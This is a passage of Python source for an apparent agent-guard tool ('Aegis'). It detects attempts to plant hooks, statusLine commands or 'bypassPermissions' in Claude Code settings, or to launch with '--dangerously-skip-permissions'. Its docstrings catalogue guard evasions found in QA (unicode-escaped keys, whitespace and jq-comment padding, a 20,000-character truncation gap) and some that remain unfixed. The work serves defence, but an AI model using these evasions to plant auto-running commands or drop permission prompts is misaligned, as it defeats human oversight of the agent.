    formatter-on-save or notification hook can be legitimate, sanctioned
    personal tooling — it just needs a human to have actually looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_CLAUDE_HOOKS=1`` set by the orchestrator/
    human before launch for the Edit/Write/MCP-tool form. A spawned agent
    cannot set its own env for a hook invocation it doesn't control, so
    neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: the user-level ``~/.claude/settings.json``/``~/.claude/
    settings.local.json`` are reached the same way `rule_self_protect`'s own
    suffix-only match reaches the user-level settings.json (no anchoring to
    project root), but this is incidental, not a design goal, and a
    relocated ``CLAUDE_CONFIG_DIR`` is not specially covered; a `hooks` value
    assembled indirectly (a templating step, a build script) rather than
    appearing as a literal is not caught; and, like every sibling guard here,
    a direct fetch-to-file write (``curl -o .claude/settings.local.json
    ...``) is caught by none of the shell branch's write-verb checks, the
    same inherited gap every other guard in this file already discloses.
    `_claude_hooks_struct_key_hit`'s recursion depth cap (12, matching
    `_flatten_strings`/`_devcontainer_struct_key_hit`) means an MCP tool's
    raw JSON args nesting the real ``hooks`` dict key beyond that depth
    evades the structural fallback — the same disclosed, deliberately
    unchanged precedent those two share, not a defect unique to this guard.

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel — the same convention every guard in this
    file follows): design/consistency review (round B) found no confirmed
    defects — verified the ``claude_hooks`` knob is wired everywhere its
    siblings are (``Policy``, all three ``loader.py`` spots, both
    ``skills.py`` knob lists, the remedy table, README), verified the
    self-protect-precedence claim above by actually running it through
    ``evaluate()`` rather than trusting the docstring, and confirmed the
    escape-hatch/mode/monitor conventions match every sibling guard exactly.
    Bypass-hunting (round A) found and closed two real, reproduced gaps:
    (1) a silent full-ALLOW bypass — JSON's own ``\\uXXXX`` escape lets the
    key ``"hooks"`` be spelled byte-for-byte differently in the raw text
    (``"\\u0068ooks"``) while a purely textual check can't see through the
    decode step it never performs; closed by `_claude_hooks_json_key_hit`,
    which parses whole-file-valid JSON content and walks the DECODED
    structure semantically, as an additional signal alongside the textual
    check rather than a replacement for it (most real edits are partial
    fragments that never parse standalone). (2) `CLAUDE_SETTINGS_CD_RE`'s
    alias list, copied from `VSCODE_CD_RE`, was missing PowerShell's
    `Push-Location` — a confirmed, reproduced live bypass; fixed locally,
    though the identical gap is inherited and still open in
    `VSCODE_CD_RE`/`DEVCONTAINER_CD_RE` (out of scope here — a
    shared-normalization-layer fix, not a per-guard one). Round A also found
    and closed a false-positive/ask-fatigue source: an earlier draft's
    `CLAUDE_HOOKS_KEY_RE` also matched a bareword dot/bracket form
    (`hooks.`/`hooks[`) on ordinary Edit/Write literal content, intended for
    jq path-expression text but with no legitimate literal-JSON shape to
    catch there — a benign string merely mentioning `hooks.json`/`hooks.md`/
    `hooks[0]` (a webhook-URL note, a doc reference) asked unnecessarily;
    dropped for Edit/Write/MCP content, with the jq-specific case still
    covered, more safely, by `CLAUDE_HOOKS_JQ_RE`'s own assignment-adjacency
    requirement. Recommended PASS after these fixes; no round C needed. Full
    suite green throughout, and a fresh ReDoS pass (adversarial inputs up to
    500,000 characters) clean on every new pattern."""
    cfg = getattr(policy, "claude_hooks", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "claude-hooks-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else " ".join(_flatten_strings(a))
        if not p or not content:
            return None
        if not patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(p):
            return None
        hit = bool(patterns.CLAUDE_HOOKS_KEY_RE.search(content)
                   or _claude_hooks_json_key_hit(content))
        if not hit and ev.action == ActionClass.MCP:
            hit = bool(_claude_hooks_struct_key_hit(a) or _claude_hooks_mcp_bareword_hit(a))
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_CLAUDE_HOOKS")
                or _claude_hooks_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "claude-hooks-protect",
                         f"'{p}' is being written with a `hooks` entry — Claude "
                         "Code executes it directly as its own subprocess on "
                         "the next matching tool call, often in this same "
                         "session, OUTSIDE the tool-call loop Aegis evaluates, "
                         "and (being gitignored by default) with no diff and "
                         "no code review. Review the change, then confirm "
                         "with AEGIS_ALLOW_CLAUDE_HOOKS=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd))
        cd_hit = bool(patterns.CLAUDE_SETTINGS_CD_RE.search(cmd))
        path_hit = bool(patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(cmd)
                         or (cd_hit and patterns.CLAUDE_LOCAL_SETTINGS_BARE_FILENAME_RE.search(cmd)))
        if not path_hit:
            return None
        jq_hit = bool(patterns.CLAUDE_HOOKS_JQ_RE.search(cmd))
        write_hit = bool(write_verb and patterns.CLAUDE_HOOKS_KEY_RE.search(cmd))
        if not (jq_hit or write_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CLAUDE_HOOKS")
                or _claude_hooks_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "claude-hooks-protect",
                         "A `hooks` entry is being planted in "
                         ".claude/settings.local.json from a shell — Claude "
                         "Code executes it directly as its own subprocess on "
                         "the next matching tool call, often in this same "
                         "session, OUTSIDE the tool-call loop Aegis "
                         "evaluates, and (being gitignored by default) with "
                         "no diff and no code review. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_CLAUDE_HOOKS=1; "
                         "a spawned agent cannot."))
    return None


def _statusline_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_STATUSLINE_WS_RUN_RE = re.compile(r"\s+")
_STATUSLINE_UNICODE_ESCAPE_RE = re.compile(r"\\u([0-9a-fA-F]{4})")


def _statusline_normalize(text: str) -> str:
    """Collapse whitespace runs to one space and decode JSON ``\\uXXXX``
    escapes before either `CLAUDE_STATUSLINE_KEY_RE`/`CLAUDE_STATUSLINE_JQ_RE`
    ever sees the text. QA finding (independent adversarial review, round A,
    reproduced): the original bounded tempered-dot/lookahead windows were
    trivially outrun with schema-legal whitespace padding (an arbitrarily
    long run of spaces/newlines between ``statusLine`` and ``type``/
    ``command`` is honored verbatim by real Claude Code and by real jq) and
    separately evaded by a JSON/jq ``\\uXXXX``-escaped key spelling that
    decodes to the exact same bytes — the identical escape class
    `_claude_hooks_json_key_hit` already closes for `hooks`, but for a
    WHOLE-FILE JSON parse only; this closes it for a partial Edit/MCP
    fragment or a raw shell command line, neither of which a standalone
    `json.loads` ever validates. A malformed ``\\u`` escape (non-hex digits)
    is left as-is rather than raising."""
    def _decode(m):
        try:
            return chr(int(m.group(1), 16))
        except ValueError:
            return m.group(0)
    decoded = _STATUSLINE_UNICODE_ESCAPE_RE.sub(_decode, text)
    return _STATUSLINE_WS_RUN_RE.sub(" ", decoded)


def _statusline_struct_key_hit(v, _depth: int = 0) -> bool:
    """Walk an MCP tool's raw (possibly nested) JSON args looking for
    ``statusLine`` as an actual DICT KEY whose value is itself a dict
    carrying a ``type`` key set to ``command`` — the same enabling-signal
    shape `CLAUDE_STATUSLINE_KEY_RE` requires textually (see that pattern's
    own comment for why ``type: command``, not a ``command`` key, is the
    gated signal), applied to a structural MCP arg shape (a filesystem
    server's own ``{"json": {"statusLine": {...}}}`` edit-tool convention)
    that no substring regex would ever see, the identical gap
    `_claude_hooks_struct_key_hit` closes for ``hooks``. Same depth cap (12)
    as its siblings for the identical cyclic/pathological-payload
    protection."""
    if _depth > 12:
        return False
    if isinstance(v, dict):
        for k, val in v.items():
            if (isinstance(k, str) and k.strip().lower() == "statusline"
                    and isinstance(val, dict)
                    and any(isinstance(tk, str) and tk.strip().lower() == "type"
                            and isinstance(tv, str) and tv.strip().lower() == "command"
                            for tk, tv in val.items())):
                return True
            if _statusline_struct_key_hit(val, _depth + 1):
                return True
        return False
    if isinstance(v, (list, tuple)):
        return any(_statusline_struct_key_hit(x, _depth + 1) for x in v)
    return False


def _statusline_mcp_bareword_hit(a: dict) -> bool:
    """Fallback signal for ``ActionClass.MCP`` only: both ``statusLine`` and
    ``command`` appear, exact-match (not substring), as plain string LEAVES
    anywhere in the (recursively) flattened raw MCP args — closes a "set
    config value"-style MCP tool's ``{"key": "statusLine", "value": {"type":
    "command", ...}}`` shape, the same bareword-leaf gap
    `_claude_hooks_mcp_bareword_hit`/`_vscode_mcp_bareword_kv_hit` already
    close for their own targets. `command` here matches whether it's the
    VALUE of a ``type`` field (the enabling shape this guard gates on) or a
    literal ``command`` field's own value — `_flatten_strings` walks dict
    VALUES only, so either shape leaves the same bareword leaf behind. Both
    signals required (not either alone) to keep this MCP-only fallback
    narrow — an unrelated leaf that merely mentions one of the two words in
    passing does not match."""
    leaves = {s.strip().lower() for s in _flatten_strings(a) if isinstance(s, str)}
    return "statusline" in leaves and "command" in leaves


def _statusline_json_key_hit(content: str) -> bool:
    """Parse ``content`` as JSON (only when it validates on its own) and walk
    the result SEMANTICALLY via `_statusline_struct_key_hit` — an additional
    signal alongside `CLAUDE_STATUSLINE_KEY_RE`'s textual check, not a
    replacement for it, the same JSON-\\uXXXX-escape-evasion closure
    `_claude_hooks_json_key_hit` already applies to ``hooks``."""
    try:
        obj = json.loads(content)
    except (ValueError, TypeError):
        return False
    return _statusline_struct_key_hit(obj)


def rule_statusline_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a ``statusLine`` command entry in
    ``.claude/settings.local.json`` — the project-local, gitignored-by-default
    sibling of ``.claude/settings.json`` that `rule_claude_hooks_protect`
    already guards for its ``hooks`` key, but not for this one.

    THREAT MODEL: Claude Code's ``statusLine`` setting names an external
    command the RUNTIME itself spawns to render the status bar, and
    re-invokes it on essentially every turn (a new assistant message, a
    `/compact`, a permission-mode change, an optional `refreshInterval`
    timer — debounced, not gated behind any of THIS file's own tool-call
    loop). A planted ``hooks`` entry in the very same file still needs a
    future PreToolUse/PostToolUse/Stop event — some tool call Aegis's own
    PreToolUse hook gets a chance to evaluate — before it fires even once. A
    planted ``statusLine.command`` needs no tool call at all: the very next
    ordinary assistant message re-spawns it, with no tool call for Aegis to
    ever see fire, and Claude Code hot-reloads settings files on change, so
    it can start on the FIRST such message after the plant, same session.
    And because the file is gitignored by design, the plant produces no
    diff, shows in no `git status`, and survives no code review, the same
    invisibility property `rule_claude_hooks_protect`/`rule_git_hooks_
    protect` already claim for their own surfaces.

    `rule_claude_hooks_protect`'s own docstring lists ``statusLine`` by name
    among the file's "plenty of other personal config ... edited for
    entirely benign reasons" it deliberately leaves ungated — true for the
    key's mere presence (a padding tweak), but not for its dangerous shape: a
    ``type: "command"`` pair, Claude Code's schema naming no other supported
    ``type``, is itself the enabling switch for an executable. Gated on PATH
    *and* that two-signal shape (`statusLine` key whose value carries
    ``type: "command"``), not the file or the bare key alone — the same
    "gate the file AND the specific dangerous key" trade-off
    `rule_claude_hooks_protect`/`rule_package_manifest_protect`/`rule_
    devcontainer_exec_protect` already make for their own manifests, one
    signal narrower here since ``statusLine`` (unlike ``hooks``) does have an
    everyday safe shape (a value-only edit — `padding`, say — that never
    re-introduces `type`).

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel — the same convention every guard in this
    file follows). Round A found and closed real, reproduced defects: (1) an
    earlier draft gated on a ``command`` KEY as the second signal rather
    than ``type: "command"`` — a confirmed two-call bypass (plant
    ``{"statusLine": {"type": "command"}}`` first, add ``command`` in a
    second, narrowly-scoped Edit that never repeats the literal substring
    ``statusLine``); closed by gating on ``type: "command"`` itself, present
    at the FIRST call. (2) the original 400-char bounded windows (both this
    pattern and `CLAUDE_STATUSLINE_JQ_RE`) were trivially outrun with
    schema-legal whitespace padding, and separately evaded by a JSON/jq
    ``\\uXXXX``-escaped key spelling; closed by `_statusline_normalize`
    (whitespace-collapse + unicode-decode) run before either pattern is
    matched. (3) `\\bjq\\b` missed drop-in clones (`gojq`, `jaq`) sharing
    jq's own path-assignment syntax; closed by widening the token match. (4)
    a `&` character inside a QUOTED jq program value (not a real shell
    control operator) stopped `CLAUDE_STATUSLINE_JQ_RE`'s lookaheads the
    same way a real one legitimately would; `&` dropped from the exclusion
    set entirely, the same "narrower false ask over a false negative"
    trade-off `rule_git_attributes_exec_protect`'s own docstring makes after
    its own four rounds of review. (5) the shell branch's ``write_hit``
    required a write-verb match, missing `sponge` (and any other
    write-verb-less sink) — the exact shape self-protect's own write-verb
    list can't see and this guard's `jq`/`sponge` coverage claims to close;
    closed by dropping the write-verb requirement for this guard's own
    content-shape check (unlike `rule_claude_hooks_protect`, which still
    carries the identical, inherited, unfixed gap — out of scope here).
    Design/consistency review (round A) additionally found the guard's
    docstring/README both overstated its trigger bar as "worse than every
    sibling guard in this file" — false; `rule_ld_preload_protect`/`rule_
    path_hijack_protect`/`rule_pysite_protect`/`rule_ipython_startup_
    protect` all already claim "no future trigger at all" for their own,
    machine-wide surfaces. Reworded above to the defensible, narrower claim:
    worse than `hooks`, specifically, in the very same file. Recommended
    PASS after these fixes; no round B needed. Full suite green throughout,
    and both new patterns clean on adversarial input up to 500,000
    characters through the live `evaluate()` pipeline.

    Config (``policy.statusline``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a
    repo's own trusted, reviewed local statusline script, say). Defaults to
    ``ask`` for the same reason every sibling ``*_protect`` guard does: a
    locally-installed, legitimate statusline script is common, sanctioned
    personal tooling — it just needs a human to have actually looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_STATUSLINE=1`` set by the orchestrator/
    human before launch for the Edit/Write/MCP-tool form. A spawned agent
    cannot set its own env for a hook invocation it doesn't control, so
    neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: reaches the user-level ``~/.claude/settings.local.json`` the
    same incidental, suffix-only way `rule_claude_hooks_protect` reaches it
    (no anchoring to project root; a relocated ``CLAUDE_CONFIG_DIR`` is not
    specially covered); a ``statusLine``/``type`` value assembled indirectly
    (a templating step, a build script) rather than appearing as a literal
    is not caught; a direct fetch-to-file write (``curl -o
    .claude/settings.local.json ...``) is caught by none of THIS guard's own
    checks — but, unlike the disclosure every other guard in this file
    carries for the same shape, this one IS closed end-to-end, by the
    separate `rule_fetch_to_file_protect` backstop, which reuses
    `CLAUDE_LOCAL_SETTINGS_PATH_RE` (the same path regex this guard and
    `rule_claude_hooks_protect` both key off) as one of its own protected
    targets; a ``statusLine`` value planted first with `type` set to
    anything OTHER than ``"command"`` (an unrecognized placeholder, say),
    then swapped to ``"command"`` in a LATER edit whose diff never repeats
    the literal substring ``statusLine``, evades detection on that second
    call — no cross-call session state, the same limitation `rule_git_hooks_
    protect`'s own split-across-calls gap already accepts, one step narrower
    than before round A's fix; a schema-illegal nested object between
    ``statusLine``'s opening brace and `type` (e.g. an extra, invalid
    sub-object) can still break the tempered-dot window — unconfirmed
    whether real Claude Code would honor such a schema-invalid entry at all
    (its own schema sets `additionalProperties: false`), so this is
    disclosed as an unresolved, likely-inert residual rather than fixed
    blind; and a comment or unrelated string that happens to spell out the
    full ``statusLine``/``type``/``command`` shape verbatim (documenting the
    threat, say) asks unnecessarily — a narrow, accepted false positive, not
    a bypass."""
    cfg = getattr(policy, "statusline", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "statusline-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else " ".join(_flatten_strings(a))
        if not p or not content:
            return None
        if not patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(p):
            return None
        hit = bool(patterns.CLAUDE_STATUSLINE_KEY_RE.search(_statusline_normalize(content))
                   or _statusline_json_key_hit(content))
        if not hit and ev.action == ActionClass.MCP:
            hit = bool(_statusline_struct_key_hit(a) or _statusline_mcp_bareword_hit(a))
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_STATUSLINE")
                or _statusline_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "statusline-protect",
                         f"'{p}' is being written with a `statusLine` entry "
                         "enabled for `type: \"command\"` — Claude Code "
                         "spawns it directly as its own subprocess on "
                         "essentially every turn, with NO tool-call trigger "
                         "needed at all, OUTSIDE the loop Aegis evaluates, "
                         "and (being gitignored by default) with no diff "
                         "and no code review. Review the change, then "
                         "confirm with AEGIS_ALLOW_STATUSLINE=1; a spawned "
                         "agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        cd_hit = bool(patterns.CLAUDE_SETTINGS_CD_RE.search(cmd))
        path_hit = bool(patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(cmd)
                         or (cd_hit and patterns.CLAUDE_LOCAL_SETTINGS_BARE_FILENAME_RE.search(cmd)))
        if not path_hit:
            return None
        normalized_cmd = _statusline_normalize(cmd)
        jq_hit = bool(patterns.CLAUDE_STATUSLINE_JQ_RE.search(normalized_cmd))
        key_hit = bool(patterns.CLAUDE_STATUSLINE_KEY_RE.search(normalized_cmd))
        if not (jq_hit or key_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_STATUSLINE")
                or _statusline_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "statusline-protect",
                         "A `statusLine` entry enabled for `type: "
                         "\"command\"` is being planted in "
                         ".claude/settings.local.json from a shell — Claude "
                         "Code spawns it directly as its own subprocess on "
                         "essentially every turn, with NO tool-call trigger "
                         "needed at all, OUTSIDE the loop Aegis evaluates, "
                         "and (being gitignored by default) with no diff "
                         "and no code review. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_STATUSLINE=1; "
                         "a spawned agent cannot."))
    return None


def _permission_bypass_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_PERMISSION_BYPASS_WS_RUN_RE = re.compile(r"\s+")
_PERMISSION_BYPASS_UNICODE_ESCAPE_RE = re.compile(r"\\u([0-9a-fA-F]{4})")


def _permission_bypass_normalize(text: str) -> str:
    """Collapse whitespace runs to one space and decode JSON ``\\uXXXX``
    escapes before either `PERMISSION_BYPASS_MODE_KEY_RE`/
    `PERMISSION_BYPASS_JQ_RE` ever sees the text — the identical evasion
    class `_statusline_normalize` closes for `statusLine`/`command`, applied
    here to `defaultMode`/`bypassPermissions`. A malformed ``\\u`` escape
    (non-hex digits) is left as-is rather than raising."""
    def _decode(m):
        try:
            return chr(int(m.group(1), 16))
        except ValueError:
            return m.group(0)
    decoded = _PERMISSION_BYPASS_UNICODE_ESCAPE_RE.sub(_decode, text)
    return _PERMISSION_BYPASS_WS_RUN_RE.sub(" ", decoded)


def _permission_bypass_struct_key_hit(v, _depth: int = 0) -> bool:
    """Walk an MCP tool's raw (possibly nested) JSON args looking for a dict
    key that IS ``defaultMode``, or ENDS WITH the dotted-path suffix
    ``.defaultMode`` (a flat ``"permissions.defaultMode"`` key some config-set
    tools use as their own convention, never actually nested), whose value is
    the string ``bypassPermissions`` — the same enabling-signal shape
    `PERMISSION_BYPASS_MODE_KEY_RE` requires textually, applied to a
    structural MCP arg shape (a filesystem server's own ``{"json":
    {"permissions": {...}}}`` edit-tool convention, or a flat dotted-key
    convention) no substring regex would see on its own, the identical gap
    `_statusline_struct_key_hit` closes for `statusLine`. A real ``defaultMode``
    key nested anywhere below a ``permissions`` wrapper is caught by this same
    check during the ordinary recursive walk — no separate "parent must be
    named `permissions`" requirement needed. QA finding (independent
    adversarial review, round A, confirmed reproduced): an earlier draft
    required the ``permissions`` wrapper explicitly and matched ``defaultMode``
    only as an exact-match key — both a flat top-level
    ``"permissions.defaultMode"`` key (no wrapper dict at all) and the
    dotted-suffix spelling sailed through untouched. Same depth cap (12) as
    its siblings."""
    if _depth > 12:
        return False
    if isinstance(v, dict):
        for k, val in v.items():
            if isinstance(k, str):
                kl = k.strip().lower()
                if ((kl == "defaultmode" or kl.endswith(".defaultmode"))
                        and isinstance(val, str) and val.strip().lower() == "bypasspermissions"):
                    return True
            if _permission_bypass_struct_key_hit(val, _depth + 1):
                return True
        return False
    if isinstance(v, (list, tuple)):
        return any(_permission_bypass_struct_key_hit(x, _depth + 1) for x in v)
    return False


def _permission_bypass_mcp_bareword_hit(a: dict) -> bool:
    """Fallback signal for ``ActionClass.MCP`` only: a ``defaultMode`` leaf
    (bare, or dotted-suffix ``...defaultmode`` — the same flat-key convention
    `_permission_bypass_struct_key_hit` covers) co-occurring with a
    ``bypassPermissions`` leaf, both exact-match, as plain string LEAVES
    anywhere in the (recursively) flattened raw MCP args — closes a "set
    config value"-style MCP tool's ``{"key": "permissions.defaultMode",
    "value": "bypassPermissions"}`` shape, the same bareword-leaf gap
    `_statusline_mcp_bareword_hit` already closes for its own target. QA
    finding (independent adversarial review, round A, confirmed reproduced):
    an earlier draft required the ``defaultmode`` leaf to match EXACTLY, which
    a real MCP set-config tool's own flattened ``"permissions.defaultMode"``
    key value never does — closed by also accepting the dotted-suffix form.
    Both signals still required to keep this MCP-only fallback narrow."""
    leaves = {s.strip().lower() for s in _flatten_strings(a) if isinstance(s, str)}
    default_mode_hit = any(leaf == "defaultmode" or leaf.endswith(".defaultmode") for leaf in leaves)
    return default_mode_hit and "bypasspermissions" in leaves


def _permission_bypass_json_key_hit(content: str) -> bool:
    """Parse ``content`` as JSON (only when it validates on its own) and walk
    the result SEMANTICALLY via `_permission_bypass_struct_key_hit` — an
    additional signal alongside `PERMISSION_BYPASS_MODE_KEY_RE`'s textual
    check, not a replacement for it, the same JSON-\\uXXXX-escape-evasion
    closure `_statusline_json_key_hit` already applies to `statusLine`."""
    try:
        obj = json.loads(content)
    except (ValueError, TypeError):
        return False
    return _permission_bypass_struct_key_hit(obj)


def rule_permission_bypass_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a ``permissions.defaultMode: "bypassPermissions"``
    entry in ``.claude/settings.local.json`` — the same project-local,
    gitignored-by-default sibling of ``.claude/settings.json``
    `rule_claude_hooks_protect`/`rule_statusline_protect` already guard for
    their own keys in this file — and block the equivalent, file-free
    ``claude --dangerously-skip-permissions``/``--permission-mode
    bypassPermissions`` CLI invocation.

    THREAT MODEL: every guard in this file protects ONE auto-exec surface —
    a hook, a statusline command, a git hook, an MCP server. This one
    protects the mechanism that decides whether the human is ever asked
    before ANY of them, planted or organic, runs at all. Claude Code prompts
    the human before a tool call unless ``permissions.defaultMode`` says
    otherwise; set to ``"bypassPermissions"``, every future Bash/Edit/Write/
    MCP-tool call in that project (or, via the CLI flag, in a freshly spawned
    session) auto-runs with no confirmation, for as long as the setting
    stands — not one planted command, but the removal of the backstop
    standing in front of every tool call this file's own rule set doesn't
    happen to have a specific pattern for. `rule_claude_hooks_protect`'s own
    docstring lists ``permissions`` by name among the file's "plenty of other
    personal config ... edited for entirely benign reasons" it deliberately
    leaves ungated — true for the key's ordinary uses (narrowing ``allow``,
    adding a project to ``additionalDirectories``), but not for this one
    value: Claude Code's own schema names exactly one string with this
    effect, the same "the value, not the key, is the enabling switch"
    property `rule_vscode_tasks_protect`'s ``runOn``/`rule_statusline_
    protect`'s `type: "command"` already establish for their own targets.

    Distinct from disabling Aegis itself: Aegis's own PreToolUse hook is a
    separate mechanism from Claude Code's native permission prompt and keeps
    running regardless of ``defaultMode`` — this guard exists because Aegis's
    own rule set, however wide, is still a denylist, not a proof of
    completeness; Claude Code's own prompt is the general-purpose backstop
    for every tool call no *_protect guard here specifically names, and
    ``bypassPermissions`` removes exactly that backstop, leaving only
    Aegis's explicit coverage between the agent and the machine.

    Two surfaces, matching the "file write and CLI form" split `rule_mcp_
    config_protect`/`rule_direnv_protect` already make for their own targets:
    (1) an Edit/Write/MCP-tool write or a shell `jq`/`sponge` scripted edit
    introducing `defaultMode: "bypassPermissions"` into `.claude/settings.
    local.json`, and (2) the CLI's own `--dangerously-skip-permissions`/
    `--permission-mode bypassPermissions` flag, which needs no file write of
    its own at all.

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel — the same convention every guard in this
    file follows). Design/consistency review (round A) found no defects:
    verified every wiring spot a sibling guard has (`Policy`, all three
    `loader.py` spots, both `skills.py` knob lists, the `_REMEDIES` table,
    README, `_CORE_RULES`), verified each specific factual docstring claim
    against the actual sibling code it cites, and confirmed the escape-
    hatch/mode/monitor conventions match every sibling guard exactly.
    Bypass-hunting (round A) found and closed three real, reproduced gaps:
    (1) a CRITICAL full bypass — `PERMISSION_BYPASS_JQ_RE`'s original
    400-char bounded lookaheads (copied from `CLAUDE_STATUSLINE_JQ_RE`) were
    defeated by a jq `#`-comment (real jq syntax, ignored by jq itself) used
    as filler: ~380 non-whitespace characters right after the `jq` token
    pushed `defaultMode`/`bypassPermissions` outside the window, and no
    other pattern in this guard fired either (a jq path-assignment has no
    colon-JSON shape, and `sponge` carries no write-verb for self-protect to
    catch) — the command evaluated to a bare `ALLOW` with no rule at all.
    Closed by dropping the fixed bound in favor of an unbounded, `;`-scoped
    lookahead (see `PERMISSION_BYPASS_JQ_RE`'s own comment for the full
    trade-off analysis); the identical shape reproduces against
    `CLAUDE_STATUSLINE_JQ_RE` too, disclosed there as a pre-existing gap in a
    different, already-shipped guard, out of scope for this guard alone to
    fix. (2) an MCP "set config value"-style tool's flat dotted-path key
    convention (`{"key": "permissions.defaultMode", "value":
    "bypassPermissions"}`) evaded both the structural walk (required a
    literal nested `permissions` dict) and the bareword fallback (required
    an exact `defaultmode` leaf); closed by accepting a dotted-path SUFFIX
    match in both. (3) the same flat dotted-key spelling as a literal JSON
    key in Edit/Write content evaded `PERMISSION_BYPASS_MODE_KEY_RE`; closed
    by widening it to accept an optional `permissions.` prefix inside the
    quoted key. Full suite green throughout (1944 tests after the fixes).
    Follow-up verification pass confirmed all three fixes close their PoCs
    with no regressions (the widened MCP-suffix/regex checks stay
    character-exact — `"myapp.notDefaultMode"`/`"my.permissions.defaultMode"`
    do not false-positive) and no ReDoS from the now-unbounded jq lookaheads,
    but also reproduced one further, real gap: filler placed BEFORE the
    signal (`jq`/the path/the assignment itself) rather than after, once long
    enough, is truncated away entirely by `normalize.scan_surface`'s own
    shared ``cmd[:_MAX]`` (20,000-char) cap — applied to the whole raw
    command before ANY pattern in ANY guard ever sees it, this guard's own
    unbounded window included — producing a silent `ALLOW` with no rule
    firing. Confirmed pre-existing in `normalize.py`, untouched by this
    commit, and shared by every guard that goes through `_shell_scan`, not
    something the jq-window fix introduced or could close on its own;
    disclosed below rather than patched here, the same disposition this
    guard already gives the analogous inherited `CLAUDE_STATUSLINE_JQ_RE`
    gap.

    Config (``policy.permission_bypass``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the gate
    — a repo's own trusted, reviewed automation that legitimately runs
    unattended, say). Defaults to ``ask`` for the same reason every sibling
    ``*_protect`` guard does: a human deliberately choosing to run a fully
    autonomous, unattended session is a real, sanctioned use of this exact
    setting — it just needs to have actually been a human's choice.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_PERMISSION_BYPASS=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: reaches the user-level ``~/.claude/settings.local.json`` the
    same incidental, suffix-only way `rule_claude_hooks_protect`/`rule_
    statusline_protect` reach it (no anchoring to project root); a
    ``defaultMode``/``bypassPermissions`` value assembled indirectly (a
    templating step, a build script) rather than appearing as a literal is
    not caught; a direct fetch-to-file write (``curl -o
    .claude/settings.local.json ...``) is caught by none of THIS guard's own
    checks, but is closed end-to-end by the separate `rule_fetch_to_file_
    protect` backstop, which reuses `CLAUDE_LOCAL_SETTINGS_PATH_RE` as one of
    its own protected targets, the same way `rule_statusline_protect`
    discloses for its own surface; the CLI-form pattern is anchored to the
    literal `claude` binary name, so an aliased/renamed binary, or a wrapper
    script that itself calls `claude --dangerously-skip-permissions`
    internally without that flag appearing in the outer command line, is not
    caught; a shell command padded with enough filler BEFORE the actual
    signal (rather than after, where this guard's own unbounded jq window
    now holds regardless of length) is truncated away by `normalize.
    scan_surface`'s own shared 20,000-character cap before this guard, or
    any other in this file, ever sees the truncated tail — a real,
    reproduced gap (QA follow-up verification pass), but one in shared
    normalization infrastructure this commit doesn't touch, not specific to
    this guard; and, matching every sibling guard here, this reaches only
    the tool-call surface Aegis's own PreToolUse hook is wired into — a CLI
    invocation from OUTSIDE any Aegis-guarded session (a human's own
    terminal, an unrelated automation) is out of scope by design, the same
